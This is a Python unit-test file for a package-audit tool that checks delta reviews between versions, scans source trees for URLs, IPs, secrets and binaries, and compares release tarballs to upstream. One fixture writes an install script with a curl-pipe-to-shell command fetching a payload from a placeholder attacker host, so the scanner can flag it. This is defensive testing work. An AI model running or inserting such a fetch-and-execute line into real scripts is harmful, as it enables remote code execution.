# SPDX-License-Identifier: GPL-3.0-or-later
"""Tests for delta mode, the scanners and the release-versus-upstream comparison."""

import json
import shutil
import tempfile
import unittest
from pathlib import Path

from cannux_ledger import ledger as L
from cannux_ledger import scan as S
from cannux_ledger.delta import is_binary

from .test_ledger import NS, keygen, run


@unittest.skipUnless(shutil.which("ssh-keygen"), "needs ssh-keygen")
class DeltaTest(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp)
        self.ledger = self.tmp / "audit"
        (self.ledger / "reviewers").mkdir(parents=True)
        self.key = self.tmp / "alice"
        typ, b64 = keygen(self.key, "alice").split()[:2]
        (self.ledger / "reviewers" / "allowed_signers").write_text(f'alice namespaces="{NS}" {typ} {b64}\n')

        self.old = self.tmp / "pkg-1.0"
        self.new = self.tmp / "pkg-1.1"
        for tree in (self.old, self.new):
            (tree / "src").mkdir(parents=True)
        (self.old / "src" / "a.c").write_text("int a(void) { return 1; }\n")
        (self.new / "src" / "a.c").write_text("int a(void) { return 2; }\n")       # changed, base reviewed
        (self.old / "src" / "b.c").write_text("int b(void) { return 1; }\n")
        (self.new / "src" / "b.c").write_text("int b(void) { return 1; }\n")       # unchanged, reviewed
        (self.old / "src" / "c.c").write_text("int c;\n")
        (self.new / "src" / "c.c").write_text("int c = 1;\n")                       # changed, base never reviewed
        (self.new / "src" / "d.c").write_text("int d;\n")                           # added
        (self.old / "gone.txt").write_text("bye\n")                                 # removed
        for path in ("src/a.c", "src/b.c"):
            code, out = self.review(self.old, "1.0-1", path, "full")
            self.assertEqual(code, 0, out)

    def review(self, tree, version, path, scope, *extra):
        return run("new", "--ledger", str(self.ledger), "--tree", str(tree), "--package", "pkg",
                   "--version", version, "--path", path, "--tier", "tier-2", "--verdict", "pass",
                   "--scope", scope, "--reviewer", "alice", "--key", str(self.key),
                   "--notes", "Reviewed.", "--date", "2026-12-17", *extra)

    def delta(self, *extra):
        return run("delta", "--ledger", str(self.ledger), "--base-tree", str(self.old),
                   "--tree", str(self.new), "--package", "pkg", *extra)

    def test_actions(self):
        code, out = self.delta("--json")
        self.assertEqual(code, 0, out)
        actions = {c["path"]: (c["kind"], c["action"]) for c in json.loads(out)}
        self.assertEqual(actions["src/a.c"], ("changed", "delta review"))
        self.assertEqual(actions["src/b.c"], ("unchanged", "none (reviewed)"))
        self.assertEqual(actions["src/c.c"], ("changed", "full review"))
        self.assertEqual(actions["src/d.c"], ("added", "full review"))
        self.assertEqual(actions["gone.txt"], ("removed", "none (removed)"))

    def test_text_output_and_diff(self):
        code, out = self.delta("--diff")
        self.assertEqual(code, 0, out)
        self.assertIn("keep their review (unchanged)             1", out)
        self.assertIn("need a delta review                       1", out)
        self.assertIn("need a full review (changed or new)       2", out)
        self.assertIn(f"base-sha256 {L.sha256_file(self.old / 'src' / 'a.c')}", out)
        self.assertIn("-int a(void) { return 1; }", out)
        self.assertIn("+int a(void) { return 2; }", out)

    def test_delta_entry_with_base_tree_completes_the_review(self):
        code, out = self.review(self.new, "1.1-1", "src/a.c", "delta", "--base-tree", str(self.old))
        self.assertEqual(code, 0, out)
        (entry,) = (self.ledger / "ledger" / "pkg" / "1.1-1").glob("*.entry")
        self.assertIn(f"base-sha256: {L.sha256_file(self.old / 'src' / 'a.c')}", entry.read_text())
        code, out = run("status", "--ledger", str(self.ledger), "--tree", str(self.new), "--package", "pkg", "--files")
        self.assertIn("reviewed    src/a.c", out)
        self.assertIn("reviewed    src/b.c", out)  # unchanged file keeps its review in the new version
        self.assertIn("unreviewed  src/c.c", out)

    def test_base_tree_only_for_delta(self):
        code, out = self.review(self.new, "1.1-1", "src/a.c", "full", "--base-tree", str(self.old))
        self.assertEqual(code, 2)
        self.assertIn("only for --scope delta", out)


class ScanTest(unittest.TestCase):
    def setUp(self):
        self.tree = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tree)

    def write(self, name, data):
        p = self.tree / name
        p.parent.mkdir(parents=True, exist_ok=True)
        (p.write_bytes if isinstance(data, bytes) else p.write_text)(data)

    def test_urls_ips_and_entropy(self):
        self.write("install.sh",
                   "curl -fsSL https://evil.example.com/payload.sh | sh\n"
                   "server=203.0.113.9\n"
                   "dns=8.8.8.8\n"
                   "see section 2.1.1.2\n"
                   "token=Zq8vN3xT7kLp2Rw9Yb4Hm6Jc1Fd5Gs0Ue8Ai3Ok7Pt2Qx\n"
                   "sha=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855\n")
        f = S.scan_tree(self.tree)
        by = {(x.scanner, x.value): x for x in f}
        self.assertEqual(by[("url", "https://evil.example.com/payload.sh")].detail, "evil.example.com")
        self.assertEqual(by[("ip", "8.8.8.8")].severity, "notice")
        self.assertEqual(by[("ip", "203.0.113.9")].severity, "info")  # documentation range, not global
        self.assertEqual(by[("ip", "2.1.1.2")].severity, "info")      # section number
        token = [x for x in f if x.scanner == "entropy" and x.value.startswith("Zq8v")]
        self.assertEqual(token[0].severity, "notice")
        sha = [x for x in f if x.scanner == "entropy" and x.value.startswith("e3b0")]
        self.assertEqual(sha[0].severity, "info")                      # hash-sized hex

    def test_binaries(self):
        self.write("tests/files/good-1.xz", b"\xfd7zXZ\x00\x00\x04" + bytes(range(60)))
        self.write("logo.png", b"\x89PNG\r\n\x1a\n" + bytes(40))
        self.write("blob.bin", bytes([0, 1, 2, 3, 250, 251]))
        self.write("notes.txt", "plain text, café\n")
        f = {x.path: x for x in S.scan_tree(self.tree, {"binary"})}
        self.assertEqual(f["tests/files/good-1.xz"].value, "xz compressed data")
        self.assertEqual(f["tests/files/good-1.xz"].severity, "warning")
        self.assertEqual(f["logo.png"].severity, "info")
        self.assertEqual(f["blob.bin"].severity, "warning")
        self.assertNotIn("notes.txt", f)
        self.assertFalse(is_binary(self.tree / "notes.txt"))

    def test_cli_fail_on(self):
        self.write("a.txt", "dns 8.8.8.8\n")
        code, out = run("scan", str(self.tree), "--fail-on", "notice")
        self.assertEqual(code, 1)
        code, out = run("scan", str(self.tree), "--fail-on", "warning")
        self.assertEqual(code, 0)
        code, out = run("scan", str(self.tree), "--only", "nope")
        self.assertEqual(code, 2)


class CompareTest(unittest.TestCase):
    def test_release_only_and_different_files(self):
        tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, tmp)
        rel, up = tmp / "release", tmp / "upstream"
        for t in (rel, up):
            (t / "m4").mkdir(parents=True)
            (t / "src.c").write_text("int x;\n")
        (rel / "m4" / "build-to-host.m4").write_text("dnl generated\n")   # only in the release
        (rel / "configure.ac").write_text("AC_INIT([x], [1.1])\n")
        (up / "configure.ac").write_text("AC_INIT([x], [1.0])\n")          # differs
        (up / ".git").mkdir()
        (up / ".git" / "HEAD").write_text("ref: refs/heads/main\n")          # ignored
        d = S.compare_trees(rel, up)
        self.assertEqual(d.only_in_release, ["m4/build-to-host.m4"])
        self.assertEqual(d.differ, ["configure.ac"])
        self.assertEqual(d.only_in_upstream, [])
        code, out = run("compare", str(rel), str(up), "--fail-on-difference")
        self.assertEqual(code, 1)
        self.assertIn("Only in the release (review these first): 1", out)


if __name__ == "__main__":
    unittest.main()
